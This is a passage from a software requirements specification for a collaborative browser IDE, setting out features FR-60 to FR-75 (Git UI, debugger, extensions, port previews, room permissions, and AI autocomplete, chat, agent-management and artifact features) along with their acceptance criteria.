* **FR-60.3 (Browser-Side Tree-sitter & TextMate WASM Parsing):** Run `web-tree-sitter` and `vscode-oniguruma` WASM in a browser Web Worker for instant zero-network syntax highlighting, bracket pair colorization, AST-accurate code folding, and Sticky Scroll headers before LSP even warms up.

### 3. Acceptance Criteria
* [ ] **AC-60.1:** Hovering over a typed TypeScript/Python symbol returns full inferred signature in **< 100ms P95**.
* [ ] **AC-60.2:** Executing `F2` Rename Symbol across 12 files updates all 12 files cleanly on disk and in Yjs for all collaborators with zero broken imports.
* [ ] **AC-60.3:** Syntax errors surface as inline squiggles and populate the Problems panel within **< 250ms** of typing pause.

---

```
================================================================================
FR-61: Full Visual Source Control (Git UI, Hunk Staging, 3-Way Merge & PR Review)
================================================================================
```

### 1. User Story
*As a developer, I want complete visual Git workflows — staging individual lines/hunks, inspecting side-by-side and inline diffs, resolving 3-way merge conflicts visually, viewing Git Blame, managing branches/stashes, and pushing/creating Pull Requests.*

### 2. Granular Functional Breakdown
* **FR-61.1 (Debounced Git Status & Graph Watcher):** Sandbox Git worker monitors working tree + `.git/HEAD` / `.git/index` and pushes structured status updates (`staged`, `unstaged`, `untracked`, `conflicted`, `ahead/behind`, branch list, stash list, commit graph DAG) over Channel `0x0A`.
* **FR-61.2 (Monaco Diff Editor & Granular Hunk/Line Staging):** Click any changed file to open side-by-side or unified Monaco Diff Editor with inline buttons to **Stage Hunk**, **Revert Hunk**, or **Stage Selected Lines** (`git apply --cached`).
* **FR-61.3 (Visual 3-Way Merge Conflict Editor):** Automatically detects `<<<<<<<` / `=======` / `>>>>>>>` conflict markers and renders a VS Code-style 3-pane merge editor (`Incoming`, `Current`, `Result`) with one-click Accept Current / Accept Incoming / Accept Both / **"Resolve with AI Agent"**.
* **FR-61.4 (Full Git Lifecycle & AI Commit Synthesis):** Support Branch Create/Checkout/Delete, Fetch/Pull/Push (via Ghost-Key Git Proxy), Interactive Stash, Commit History Graph with file diffs, Inline Git Blame gutter annotations (`Author • 2d ago • Commit summary`), Pull Request creation directly to GitHub/GitLab, and one-click **"Generate Commit Message with AI"** from staged diff.

### 3. Acceptance Criteria
* [ ] **AC-61.1:** Modifying a file updates the Source Control badge and inline editor diff gutters within < 500ms.
* [ ] **AC-61.2:** Staging a single 3-line hunk inside a file with 30 modified lines stages only those 3 lines (`git diff --cached` verified).
* [ ] **AC-61.3:** Resolving a merge conflict in the 3-way editor produces a clean, conflict-marker-free commit verified by `git status`.

---

```
================================================================================
FR-62: Live Port Forwarding, Wildcard Preview Proxy & Embedded DevTools Mirror
================================================================================
```

### 1. User Story
*As a developer, I want any web server started in my workspace (React, Vite, Next.js, FastAPI, Express) to be auto-detected and previewable live inside an embedded IDE pane with Hot Module Replacement (HMR), responsive device emulation, and browser console/network visibility.*

### 2. Granular Functional Breakdown
* **FR-62.1 (Automatic Kernel Port Discovery):** Sandbox daemon polls `/proc/net/tcp` & `/proc/net/tcp6` every 1s for newly bound `LISTEN` sockets (excluding internal daemon ports) and emits `sandbox:port_opened { port, processName, pid }`.
* **FR-62.2 (Authenticated Wildcard Preview Reverse Proxy):** Envoy exposes `https://{port}-{roomId}.preview.{domain}/` with full HTTP/1.1, HTTP/2, and WebSocket upgrade proxying (preserving Vite/Webpack HMR WebSockets!). Enforces workspace membership cookie/ticket auth by default with an explicit **"Make Port Public (Shareable Link)"** toggle gated by Room Leader (`FR-69`).
* **FR-62.3 (Embedded Preview Pane & Device Frame):** Dockable IDE panel featuring URL bar, Back/Forward/Reload, Mobile/Tablet/Desktop viewport switcher, Pop-out External Tab, **Element Inspector ("Click element -> Send DOM/React Component to Agent")**, and a **Ports Manager Table** (Port, Label, Visibility, Local Address, Running Process).

### 3. Acceptance Criteria
* [ ] **AC-62.1:** Running `npm run dev` on port `5173` surfaces an "Open Preview (5173)" toast within 2 seconds.
* [ ] **AC-62.2:** Editing a React component updates the embedded preview via WebSocket HMR without full page reload.
* [ ] **AC-62.3:** Accessing a private preview URL from an unauthenticated incognito browser redirects to CollabIDE login (`401/302`).

---

```
================================================================================
FR-63: Full VS Code Workbench Shell Parity (Layout, Palette, Multi-Root & Themes)
================================================================================
```

### 1. User Story
*As a software engineer, I expect the browser IDE to feel indistinguishable from desktop VS Code/Antigravity — with split editor grids, Command Palette, Quick Open, Breadcrumbs, Minimap, Sticky Scroll, multi-cursor editing, custom keybindings, themes, and full workspace layout persistence.*

### 2. Granular Functional Breakdown
* **FR-63.1 (Dockable Multi-Region Workbench Architecture):** Built with a zero-jank split-pane docking engine (e.g., `dockview` / custom CSS Grid + ResizeObserver) providing:
  - **Activity Bar** (Explorer, Search, Source Control, Run & Debug, Extensions, Testing, Agent Sidebar, Mission Control Toggle, Settings/Vault).
  - **Primary Left Sidebar** (collapsible/resizable) + **Editor Grid** (unlimited horizontal/vertical split Editor Groups, drag-and-drop tabs, pin/preview tabs, dirty dot indicators) + **Bottom Panel** (Problems, Output, Debug Console, Terminal, Ports) + **Right Auxiliary Sidebar** (Agent Chat / Artifacts / Embedded Browser / Swarm Pane) + **Status Bar** (Branch, Sync, Errors/Warnings count, Line:Col, Encoding, EOL, Language Mode, Active Agent Model/Cost, Connection Latency ms, Active Voice Huddle pill).
* **FR-63.2 (Command Palette & Fuzzy Quick Open):**
  - `Ctrl/Cmd+Shift+P`: Fuzzy Command Palette indexing every IDE, Git, Terminal, Extension, and Agent command with keybinding hints and recently-used ranking.
  - `Ctrl/Cmd+P`: Instant Quick Open file picker backed by workspace file index (`@symbol` for file symbols, `#symbol` for workspace symbols, `:line` for line jump).
* **FR-63.3 (Pro Editor Features):** Multi-cursor (`Alt+Click`, `Ctrl/Cmd+D`), Column/Box selection, Sticky Scroll (pinned enclosing class/function headers via Tree-sitter/LSP), Minimap, Breadcrumbs bar, Bracket Pair Colorization, Folding, Emmet abbreviations, Zen Mode (`Ctrl+K Z`), and User/Workspace `settings.json` with visual Settings UI.
* **FR-63.4 (Keybinding Profiles, Themes & Multi-Root Workspaces):**
  - Keymap presets: VS Code Default, Vim (`monaco-vim`), Emacs, JetBrains; customizable `keybindings.json`.
  - Full TextMate/VS Code JSON Color Theme & File Icon Theme loader (Dark+, Light+, Monokai, Dracula, Tokyo Night, High Contrast + OpenVSX themes).
  - **Multi-Root Workspaces (`.code-workspace`):** Attach multiple repositories/directories into one unified Explorer, Search, LSP, and Agent workspace context (`/add-dir`).

### 3. Acceptance Criteria
* [ ] **AC-63.1:** `Ctrl/Cmd+P` fuzzy-matches across 50,000 workspace paths in **< 25ms** keystroke latency.
* [ ] **AC-63.2:** Dragging an open editor tab into a 2x2 split grid preserves live Yjs collaborative editing and synchronized cursors across all 4 panes independently.
* [ ] **AC-63.3:** Layout geometry, open tabs, active theme, and keymap persist per user in MongoDB/IndexedDB and restore cleanly across sessions.

---

```
================================================================================
FR-64: Ripgrep-Powered Global Search & Structural Find-and-Replace
================================================================================
```

### 1. User Story
*As a developer working in a large codebase, I want instant regex/glob/case-sensitive search and multi-file replace with diff previews across tens of thousands of files.*

### 2. Granular Functional Breakdown
* **FR-64.1 (Streaming Ripgrep Backend):** Sandbox executes `rg --json --max-columns 500` over workspace files (automatically honoring `.gitignore` with toggleable override), streaming matched file groups and line/column offsets over Channel `0x0A` with cancellation (`AbortSignal`) on every keystroke.
* **FR-64.2 (Filter Controls & Context Lines):** Toggle Regex (`.*`), Match Case (`Aa`), Whole Word (`ab`), Preserve Case on Replace, Files to Include (`src/**/*.ts`), Files to Exclude (`**/*.test.ts`), and Context Lines slider.
* **FR-64.3 (Safe Collaborative Multi-File Replace):** Preview every replacement inline before applying; executing "Replace All" writes changes atomically via `vfs-crdt-bridge` (`SDR-06`) and creates an automatic Undo Checkpoint (`SDR-14`) so accidental global replaces are 1-click reversible.

### 3. Acceptance Criteria
* [ ] **AC-64.1:** Searching a regex pattern across a 20,000-file repository streams first results in **< 80ms** and completes in **< 400ms**.
* [ ] **AC-64.2:** Replacing across 50 open and closed files updates all collaborators' editors with zero merge corruption and supports one-click rollback.

---

```
================================================================================
FR-65: Integrated Visual Debugger via Debug Adapter Protocol (DAP)
================================================================================
```

### 1. User Story
*As a developer, I want to set breakpoints, conditional breakpoints, and logpoints in Monaco, step through code line-by-line, inspect local/closure variables, evaluate expressions in a Debug Console, and debug collaboratively.*

### 2. Granular Functional Breakdown
* **FR-65.1 (Multi-Language DAP Orchestration):** Sandbox `collab-dap-mux` (`SDR-10`) launches standard Debug Adapters over Channel `0x06`: Node.js/TypeScript (`vscode-js-debug`), Python (`debugpy`), C/C++/Rust (`codelldb` / `gdb-mi`), Go (`delve`), Java (`java-debug`).
* **FR-65.2 (Full Debugger UI):**
  - Editor gutter breakpoints (standard red dot, conditional expression, hit-count, logpoint diamond, inline exception widgets).
  - Run & Debug Sidebar: **Variables** (expandable lazy object tree), **Watch Expressions**, **Call Stack** (with async/thread frame switcher), **Breakpoints** list, and **Debug Toolbar** (Continue `F5`, Step Over `F10`, Step Into `F11`, Step Out `Shift+F11`, Restart, Stop).
  - **Debug Console REPL:** Evaluate arbitrary expressions in the paused stack frame context.
  - **`launch.json` Configuration:** Auto-detect project runtime and generate `.vscode/launch.json` templates; also allow AI Agents to launch/inspect failing debug sessions via DAP tools!

### 3. Acceptance Criteria
* [ ] **AC-65.1:** Setting a breakpoint in a Node.js or Python file and pressing `F5` pauses execution on that line, highlights the active line in yellow across Monaco, and populates local variables in **< 300ms**.
* [ ] **AC-65.2:** Evaluating `user.roles.length` in the Debug Console returns the exact live runtime value from the paused stack frame.

---

```
================================================================================
FR-66: Eclipse OpenVSX Extension Marketplace & Dual Extension Host Runtime
================================================================================
```

### 1. User Story
*As a developer, I want to search, install, enable, disable, and configure VS Code-compatible extensions directly inside CollabIDE from the open-source OpenVSX Registry without vendor lock-in.*

### 2. Granular Functional Breakdown
* **FR-66.1 (OpenVSX Registry Client):** Browse, search, view READMEs/versions/ratings, and install `.vsix` packages directly from `https://open-vsx.org/api` (plus optional self-hosted enterprise private VSIX registry URL).
* **FR-66.2 (Automatic Host Placement & Isolation — `SDR-10`):**
  - Extensions declaring `"browser"` entrypoints (themes, keymaps, pure web tools) execute inside the browser's **Web Worker Extension Host**.
  - Extensions requiring Node.js/native filesystem/LSPs execute inside the workspace sandbox's **Remote Node.js Extension Host**.
* **FR-66.3 (Workspace Recommendations & Security Scanning):** Support `.vscode/extensions.json` team recommendations; display declared extension permissions/publisher verification badges; enforce Room Leader approval before installing workspace-wide sandbox extensions (`FR-69`).

### 3. Acceptance Criteria
* [ ] **AC-66.1:** Installing a theme extension (Web Worker) and a linter/formatter extension (Remote Host) from OpenVSX activates both cleanly without reloading the browser.
* [ ] **AC-66.2:** A malicious or buggy extension cannot read the user's in-memory JWT access token or Ghost-Key real API keys.

---

```
================================================================================
FR-67: Integrated Test Explorer, Inline Coverage & Task Runner
================================================================================
```

### 1. User Story
*As a developer, I want a unified Test Explorer to discover and run unit/integration tests with inline pass/fail gutters, code coverage overlays, and `.vscode/tasks.json` build tasks.*

### 2. Granular Functional Breakdown
* **FR-67.1 (Auto-Discovery & Adapter Suite):** Auto-detect `vitest`, `jest`, `mocha`, `pytest`, `go test`, `cargo test`, and `ctest`; render a hierarchical Test Tree (Suites -> Tests) with inline green check / red X / spinner icons directly beside `test(...)` / `def test_...` lines in Monaco.
* **FR-67.2 (Coverage & Failure Diffs):** Parse LCOV / JSON coverage reports to render green/red coverage bars in the editor gutter; show expected vs. actual diff widgets on test failure with one-click **"Fix Failing Test with Agent"**.
* **FR-67.3 (Task Runner & Problem Matchers):** Execute `.vscode/tasks.json` compound/watch tasks in dedicated terminal tabs, parsing compiler output into the Problems Panel.

### 3. Acceptance Criteria
* [ ] **AC-67.1:** Running a `pytest` or `vitest` suite updates inline test status badges and populates failure tracebacks within 300ms of test completion.

---

```
================================================================================
FR-68: Collaborative Follow Mode, Code Review Threads, SFU Huddles & Persistent Chat
================================================================================
```

### 1. User Story
*As a remote engineering team or classroom, we want Google Meet-quality audio/video/screen-share huddles, Discord-grade persistent threaded room chat & read badges, WhatsApp-grade reliable delivery receipts, Google-Docs-style inline code comment threads, and 1-click "Follow Collaborator" viewport syncing.*

### 2. Granular Functional Breakdown
* **FR-68.1 (SFU Audio/Video/Screen-Share Huddles — `SDR-07`):**
  - Dockable / Picture-in-Picture huddle strip inside the IDE header with: Mute/Unmute, Push-to-Talk (`Space` hold), AI Background Noise Suppression (RNNoise WASM), Input/Output Device Switcher, Active Speaker Audio Waveform, optional Webcam Grid (Simulcast/SVC), **1080p Detail Screen Sharing**, Raise Hand queue (academic classrooms), and **E2EE SFrame/MLS Lock Indicator**.
* **FR-68.2 (Persistent Threaded Room Chat — `SDR-08`):**
  - Channels per workspace (`#general`, `#code-review`, `#agent-feed`, plus custom channels), Markdown + syntax-highlighted code blocks, `@user` / `@agent` / `@file:line` mentions, threaded replies, emoji reactions, full-text message search, unread divider bar, Snowflake cursor pagination, and **4-state delivery receipts** (`✓` Server ACK, `✓✓` Delivered, highlighted `✓✓` Read).
* **FR-68.3 (Inline Anchored Code Comment Threads):**
  - Highlight any line range in Monaco -> "Add Comment Thread". Anchor positions track code insertions/deletions dynamically using **Yjs Relative Positions (`Y.RelativePosition`)** so comments never drift onto the wrong lines as collaborators or agents edit above them! Supports Resolve/Reopen and **"Ask Agent to Address Review Comment"**.
* **FR-68.4 (Follow Mode & Spotlight Presenter Mode):**
  - Click any collaborator's avatar to **Follow** their active file, tab switch, and smooth scroll viewport (instantly detaches if you scroll manually).
  - Room Leader can activate **Spotlight Mode** (syncing all Viewers' viewports to the instructor's screen during live lectures).

### 3. Acceptance Criteria
* [ ] **AC-68.1:** Adding 40 lines above an anchored inline code comment shifts the comment thread automatically down by 40 lines via `Y.RelativePosition` across all browsers.
* [ ] **AC-68.2:** Starting an SFU Huddle with 20 peers + 1 1080p screen share maintains crisp code legibility and < 150ms audio latency.
* [ ] **AC-68.3:** Clicking "Follow" on User B mirrors User B's file switches and scroll position within < 80ms.

---

```
================================================================================
FR-69: Room Leader Real-Time Governance & RBAC Extension for AI Agents & Sandboxes
================================================================================
```

### 1. User Story
*As a Room Leader (instructor or tech lead), I need granular live control over who can edit code, type in terminals, install extensions, expose preview ports, or invoke AI agents (and spend my sponsored API budget).*

### 2. Granular Functional Breakdown
* **FR-69.1 (Granular Capability Bitmask Matrix):** Extend Phase 1 roles (`Room Leader`, `Editor`, `Viewer`) with fine-grained live-toggleable capabilities enforced server-side (`NFR-18`, `SDR-01.5`):
  - `crdt:write` (Edit code files)
  - `pty:read` / `pty:write` (Watch vs. execute commands in workspace terminal)
  - `agent:view` / `agent:invoke` / `agent:approve_tools` (Watch agent streams vs. prompt agents vs. approve destructive tool calls)
  - `port:public_share` (Expose preview URL publicly)
  - `ext:install` (Install OpenVSX / Agent Marketplace plugins)
  - `media:speak` / `media:video` / `media:screenshare` (SFU publish permissions)
* **FR-69.2 (Exam / Locked Lab Mode):** One-click Instructor toggle disabling AI Tab, Agent Chat, and External Web Search for supervised university coding exams, auditable in session logs.
* **FR-69.3 (API Budget Sponsorship Control):** Workspace owner can set a shared room sponsor cap (e.g., \$5.00 total, \$0.50 per collaborator) enforced strictly by the Ghost-Key Proxy (`SDR-12`).

### 3. Acceptance Criteria
* [ ] **AC-69.1:** Revoking `agent:invoke` from a collaborator immediately rejects their next prompt with `4403 CAPABILITY_REVOKED` without disconnecting their editor.
* [ ] **AC-69.2:** Toggling Exam Mode immediately hides AI surfaces and returns `403 EXAM_MODE_ACTIVE` on all server-side AI/proxy routes.

---

## 7. Granular Antigravity IDE, Antigravity 2.0 & Claude Code Parity Requirements (FR-70 – FR-88)

```
================================================================================
FR-70: Passive AI Modality — Antigravity Tab (Autocomplete, Supercomplete, Jump & Import)
================================================================================
```

### 1. User Story
*As a developer writing code in Monaco, I want ultra-low-latency next-intent predictions routed to a single `Tab` keystroke — including inline ghost completions, multi-line floating Supercomplete diffs (with deletions), Tab-to-Jump cursor prediction, and automatic Tab-to-Import.*

### 2. Granular Functional Breakdown
* **FR-70.1 (Context Assembly Engine):** On 120ms debounce after keystroke (with automatic abort of prior in-flight request via `AbortController`), assemble a bounded FIM (Fill-in-the-Middle) / Next-Edit context packet:
  - Prefix/suffix around cursor (±150 lines), active AST enclosing scope (Tree-sitter), recently visited open tabs (top 3 via recency-weighted Jaccard token overlap), last 50 lines of recent terminal error output (OSC 633), recent user edit diff history (last 5 edits), and optional clipboard snippet (opt-in setting).
* **FR-70.2 (Inline Ghost Autocomplete & Floating Supercomplete Diff):**
  - **Autocomplete:** Renders dimmed inline ghost text directly at cursor via Monaco `InlineCompletionsProvider`.
  - **Supercomplete:** When the predicted next intent involves multi-line edits or **deletions** (e.g., renaming a variable across 6 nearby lines or refactoring a function signature), renders a crisp floating inline diff widget showing red strikethrough deletions + green additions beside the target lines.
* **FR-70.3 (Tab-to-Jump & Tab-to-Import):**
  - **Tab-to-Jump:** After accepting an edit (e.g., updating a parameter in a function definition), predicts the next logical edit location (e.g., the call site 18 lines down) and shows a subtle `Tab ↳ Jump to line 84` gutter badge; pressing `Tab` jumps the cursor straight there and primes the next Supercomplete diff!
  - **Tab-to-Import:** Detects newly referenced unimported symbols via LSP diagnostics and automatically inserts the required `import` / `from ... import` statement at the top of the file on `Tab` acceptance.
* **FR-70.4 (Granular Keystroke Controls):**
  - `Tab`: Accept full suggestion / Supercomplete diff / Jump.
  - `Esc`: Dismiss immediately.
  - `Ctrl+→` (Win/Linux) / `Cmd+→` (macOS): Accept partial word-by-word or line-by-line.
  - Dedicated fast-tier model routing (e.g., Gemini Flash-Lite / Claude Haiku / local FIM model via Ollama/vLLM) targeting **P95 TTFT < 180ms** (`NFR-67`) with client-side prefix speculative caching.

### 3. Acceptance Criteria
* [ ] **AC-70.1:** Inline autocomplete renders ghost text in **< 180ms P95** under normal network conditions and cancels stale requests cleanly without flickering.
* [ ] **AC-70.2:** Modifying a TypeScript interface property triggers a Tab-to-Jump hint to the mismatched object literal below, and pressing `Tab` twice jumps and applies the matching Supercomplete fix.
* [ ] **AC-70.3:** Accepting a completion referencing `useMemo` automatically inserts `import { useMemo } from 'react'` at the top of the file.

---

```
================================================================================
FR-71: Instructive AI Modality — Inline Command (Ctrl/Cmd+I), Code Lenses & Visual Diffs
================================================================================
```

### 1. User Story
*As a developer, I want to press `Ctrl/Cmd+I` anywhere in the editor to perform localized code generation or refactoring, click Code Lenses above functions ("Refactor", "Write Tests", "Explain"), trigger 1-click Diagnostic Auto-Fix on compiler errors, and review every proposed change via inline red/green diff overlays.*

### 2. Granular Functional Breakdown
* **FR-71.1 (Inline Command Palette — `Ctrl/Cmd+I`):**
  - With a code selection: Opens a floating prompt bar anchored above the selection (`"Edit lines 42–68..."`), strictly constraining model edits to the selected range (plus required imports).
  - Without a selection: Generates net-new code or docstrings/comments directly at the cursor position.
  - Supports multi-turn follow-up refinement inside the inline widget before committing.
* **FR-71.2 (Inline Symbol Code Lenses):**
  - Driven by LSP/Tree-sitter document symbols, renders subtle clickable actions above classes, functions, and methods: `Explain` | `Refactor` | `Generate Tests` | `Add Docs` (toggleable in Settings).
* **FR-71.3 (Inline Visual Diff Hunk Review Overlay):**
  - Every edit proposed by Inline Command, Sidebar Agent, `claude` CLI, or `agy` CLI renders directly in Monaco with red/green line-level + intra-line character diff decorations and floating per-hunk controls: **`Accept (Ctrl+Y)`**, **`Reject (Ctrl+N)`**, **`Accept File`**, **`Reject All`**, plus a **"Next/Prev Hunk"** stepper bar across multi-file edits.
* **FR-71.4 (Diagnostic Auto-Fix):**
  - Hovering over any LSP red/yellow error squiggle or clicking any entry in the Problems Panel offers **"Fix with Agent"** (injecting the exact file region, LSP error message, related type definitions, and compiler stack trace into an inline fix turn).

### 3. Acceptance Criteria
* [ ] **AC-71.1:** Highlighting a 15-line function, pressing `Ctrl+I`, and typing `"convert to async/await with try/catch"` streams an inline red/green diff overlay in < 1.5s; clicking `Reject` restores exact original bytes via Yjs with zero artifacts.
* [ ] **AC-71.2:** Clicking "Fix with Agent" on a TypeScript type mismatch resolves the error and clears the LSP red squiggle automatically.

---

```
================================================================================
FR-72: Collaborative Sidebar Chat, Agent/Planning/Fast Modes & Rich @-Mention Engine
================================================================================
```

### 1. User Story
*As a developer, I want an Antigravity-grade Sidebar Chat supporting Fast, Planning, and autonomous Agent modes, rich `@`-mentions for files/folders/symbols/terminals/conversations/rules/MCP tools, drag-and-drop image & document attachments, and live streaming reasoning thoughts.*

### 2. Granular Functional Breakdown
* **FR-72.1 (Execution Modes Switcher):**
  - **Fast Mode (`/fast`):** Low-latency direct execution for targeted edits and Q&A without generating formal plan artifacts.
  - **Planning Mode (`/plan`):** Deep research phase that analyzes the codebase, asks clarifying multiple-choice questions (`ask_question` UI widget), produces a structured **Implementation Plan Artifact** (`FR-74`) with a **`Proceed`** approval gate, and executes only after human sign-off.
  - **Autonomous Agent Mode:** Full multi-step read/write/grep/terminal/browser/MCP loop with live collapsible tool cards, streaming reasoning/thought drawers, and real-time `update_focus` + `update_steps` progress UI.
* **FR-72.2 (Rich `@`-Mention Autocomplete & Context Injection):** Typing `@` opens a fuzzy grouped picker supporting:
  - `@file` / `@folder` (fuzzy workspace paths with optional `#L10-L50` line range slicing)
  - `@symbol` (LSP workspace symbols — classes, interfaces, functions)
  - `@terminal` (active PTY terminal sessions + recent OSC 633 command blocks)
  - `@git` (`@git:diff`, `@git:staged`, `@git:branch`, specific commits)
  - `@problems` (current workspace LSP diagnostics/errors)
  - `@conversation` (reference prior conversation transcripts by title/ID)
  - `@rule` / `@skill` / `@mcp` (explicitly invoke rules, skills, or MCP resources/tools)
  - `@web` / `@docs` (indexed documentation or live web search)
* **FR-72.3 (Multimodal Media Uploads & Drag-and-Drop):** Paste (`Ctrl/Cmd+V`) or drag-and-drop PNG/JPEG/WebP screenshots, UI mockups, PDFs, audio, or short video clips directly into the prompt box; validated for size/MIME, virus/magic-byte checked, stored in workspace ephemeral artifact storage, and passed as multimodal model inputs.
* **FR-72.4 (Interactive Structured Clarification Cards — `ask_question`):** When requirements are ambiguous, the agent renders clean single-select or multi-select multiple-choice question cards (with `(Recommended)` badge and custom "Other" text input) directly inline in chat before modifying code.

### 3. Acceptance Criteria
* [ ] **AC-72.1:** Typing `@` and selecting `@terminal:1` + `@file:server.js#L1-L80` injects both contexts visibly as removable context chips and streams an accurate fix referencing exact terminal stderr lines.
* [ ] **AC-72.2:** Pasting a UI screenshot into the chat canvas lets the agent identify layout discrepancies and propose exact CSS/JSX fixes.

---

```
================================================================================
FR-73: Mission Control / Agent Manager Surface (Antigravity 2.0 Parity)
================================================================================
```

### 1. User Story
*As a software engineer running multiple autonomous tasks simultaneously across workspaces, I want an Antigravity 2.0 "Mission Control" command center — complete with Inbox notifications, multi-workspace agent roster, live focus indicators, live steps checklists, and an Auxiliary Inspector Pane (Subagents, Background Tasks, Artifacts, Files Changed, Terminals).*

### 2. Granular Functional Breakdown
* **FR-73.1 (Instant Surface Switcher — `Ctrl/Cmd+E`):** Toggle seamlessly between **Editor View** (full VS Code workbench + sidebar chat) and **Mission Control View** (Antigravity 2.0 parallel agent orchestration canvas) without interrupting running agents, terminals, or voice huddles.
* **FR-73.2 (Mission Control Left Sidebar):**
  - **Inbox (Unified Attention Queue):** Highlights every conversation/subagent across all workspaces currently waiting for human review — Pending Tool Permission Approval, Implementation Plan `Proceed` Gate, `ask_question` Clarification, Browser Login/CAPTCHA Handoff, or Task Completed / Failed.
  - **Active Conversations & Workspaces Tree:** Grouped by repository/workspace with live state badges (`Working`, `Waiting for Input`, `Idle`, `Scheduled`, `Error`), pin/star/archive/tag/rename/delete controls (`conversations` API parity).
  - **Quick Navigation:** New Conversation, Projects, Scheduled Tasks, Skills & Customizations, Plugins & Marketplace, Settings.
* **FR-73.3 (Live Status Telemetry in Chat Canvas):**
  - **Live Focus Pill (`update_focus`):** Compact present-participle status badge shown while tool calls are collapsed (e.g., `"Running integration tests to verify fix"`).
  - **Live Steps Checklist (`update_steps`):** Collapsible ordered task checklist (`pending | in_progress | done | skipped | failed`) updated live as the agent progresses.
  - **Per-Turn Diff Summary Bar:** Shows `+142 / -38 across 5 files` with quick jump to full Review Diff Drawer.
* **FR-73.4 (Auxiliary Inspector Pane — Antigravity 2.0 Parity):** Tabbed right-hand inspector displaying live workspace execution state:
  1. **Artifacts Tab:** Tree & viewer for all Plans, Walkthroughs, Diagrams, Screenshots, Recordings, and Generative UI widgets generated in the conversation.
  2. **Files Changed Tab:** Aggregated git/session diff list with per-file Accept/Reject, side-by-side Monaco Diff, and inline commenting.
  3. **Subagents Tab:** Live tree of parent + child subagents, their roles, models, workspace isolation mode (`inherit | share | branch`), live state, and click-to-inspect sub-transcript.
  4. **Background Tasks Tab:** Active commands, dev servers, daemons, cron schedules, and running workflows with live tail logs, `send_input`, and `kill` controls (`manage_task`).
  5. **Terminals Tab:** Live thumbnails/streams of all active agent & user PTY terminals.
  6. **Browser Tab:** Embedded live CDP Browser Subagent stream & interactive takeover canvas (`FR-75`).
* **FR-73.5 (Desktop Browser Notifications):** Optional Web Push / Browser Notification API alerts when a long-running background task finishes or pauses for human approval while the tab is unfocused.

### 3. Acceptance Criteria
* [ ] **AC-73.1:** Launching 3 concurrent agent conversations across 2 projects displays all 3 live in Mission Control; when Agent #2 pauses on a destructive command approval, it immediately surfaces at the top of the Inbox with 1-click Approve/Deny.
* [ ] **AC-73.2:** Auxiliary Pane accurately reflects real-time subagent states, live terminal output, changed file counts, and newly created artifacts within < 200ms of backend events.

---

```
================================================================================
FR-74: First-Class Structured Artifacts Engine, Generative UI & Inline Commenting
================================================================================
```

### 1. User Story
*As a developer collaborating with AI agents, I want agents to deliver structured, human-verifiable Artifacts — Implementation Plans with `Proceed` gates, Walkthroughs, Mermaid diagrams, KaTeX math, Carousels, Browser Recordings, Image assets, and interactive HTML Generative UI widgets — and I want to leave Google-Docs-style inline comments directly on any paragraph or code block to steer the agent before execution.*

### 2. Granular Functional Breakdown
* **FR-74.1 (First-Class Artifact Storage & Metadata Contract):**
  - Stored persistently under `.collabide/brain/{conversationId}/` (with dedicated `scratch/` directory for ephemeral scripts/intermediate data).
  - Supports structured `ArtifactMetadata`: `{ summary, userFacing: boolean, requestFeedback: boolean, artifactType: "plan" | "walkthrough" | "task" | "report" | "generative_ui" | "media" }`.
  - When `requestFeedback: true`, the Artifact viewer renders a prominent **`Proceed` (Approve & Execute)** button alongside **`Request Revisions`**.
* **FR-74.2 (Rich Artifact Rendering Engine):**
  - **GitHub Flavored Markdown + Alerts:** Full GFM tables, task lists, syntax-highlighted code blocks, and styled callout alerts (`[!NOTE]`, `[!TIP]`, `[!IMPORTANT]`, `[!WARNING]`, `[!CAUTION]`).
  - **Mermaid Diagrams:** Client-side renderer supporting `flowchart`, `sequenceDiagram`, `stateDiagram-v2`, `classDiagram`, `erDiagram`, `xychart-beta` with pan/zoom and SVG export.
  - **KaTeX LaTeX Math:** Inline `$...$` / `\(...\)` and display `$$...$$` / `\[...\]` rendering with proper literal `\$` escaping.
  - **Carousels:** Native ```` ```carousel ```` with `<!-- slide -->` separators for before/after screenshots, UI progressions, and multi-slide walkthroughs.
  - **Clickable File & Conversation Links:** `file:///abs/path#L10-L25` opens the target file and highlights lines 10–25 in Monaco; `conversation://{id}` navigates directly to linked subagent/past conversations.
  - **Embedded Media & Image Generation:** Renders PNG/WebP screenshots, WebM browser subagent recordings, and generated/edited UI mockup assets (via integrated `image-generator` subagent / Imagen/BYOK image provider).
* **FR-74.3 (Interactive Generative UI — Sandboxed HTML Widgets):**
  - Agents can render live interactive HTML/CSS/JS/SVG/Canvas widgets inline in chat or as standalone artifacts (interactive architecture visualizers, algorithm steppers, live telemetry charts, interactive system simulators).
  - Strictly rendered inside a hardened sandboxed iframe (`sandbox="allow-scripts"` with strict CSP blocking network exfiltration and zero access to parent DOM/cookies/tokens) communicating with the IDE solely via an allowlisted `postMessage` bridge.
* **FR-74.4 (Human-in-the-Loop Inline Artifact Commenting):**
  - Highlight any text range, heading, or code line inside an Implementation Plan or Report Artifact -> click **"Add Comment"** -> queue multiple targeted feedback notes (e.g., *"Use Ed25519 instead of RS256 here"*, *"Don't migrate this table yet"*).
  - Clicking **"Submit Review"** injects all anchored comments + quoted excerpts into the agent's next turn so the agent updates the Artifact and waits for re-approval before touching project code!
  - In collaborative rooms, multiple team members see and add Artifact comments in real time via Yjs!

### 3. Acceptance Criteria
* [ ] **AC-74.1:** An Implementation Plan created with `requestFeedback: true` pauses agent execution and presents a `Proceed` button; leaving 3 inline comments and clicking `Submit Review` causes the agent to revise the plan addressing all 3 points before proceeding.
* [ ] **AC-74.2:** A Generative UI interactive HTML chart renders smoothly inside a sandboxed iframe and throws a CSP/SecurityError if it attempts to access `window.parent.document` or fetch an unauthorized external domain.
* [ ] **AC-74.3:** Clicking a `file:///workspace/src/auth.js#L45-L60` link inside a Walkthrough Artifact opens `auth.js` in Monaco with lines 45–60 scrolled into view and highlighted.

---

```
================================================================================
FR-75: Integrated Autonomous Browser Subagent & Live Interactive Browser Canvas
================================================================================
```

### 1. User Story
*As a developer building web applications, I want an autonomous Browser Subagent that opens my running dev server (or allowed external sites) in a real Chromium browser, interacts with the UI, inspects visual layout/console/network errors, records video verification proofs, and pauses seamlessly for me to complete logins or CAPTCHAs directly inside my IDE.*

### 2. Granular Functional Breakdown
* **FR-75.1 (Full Browser Automation Action Suite — CDP Powered, `SDR-13`):**
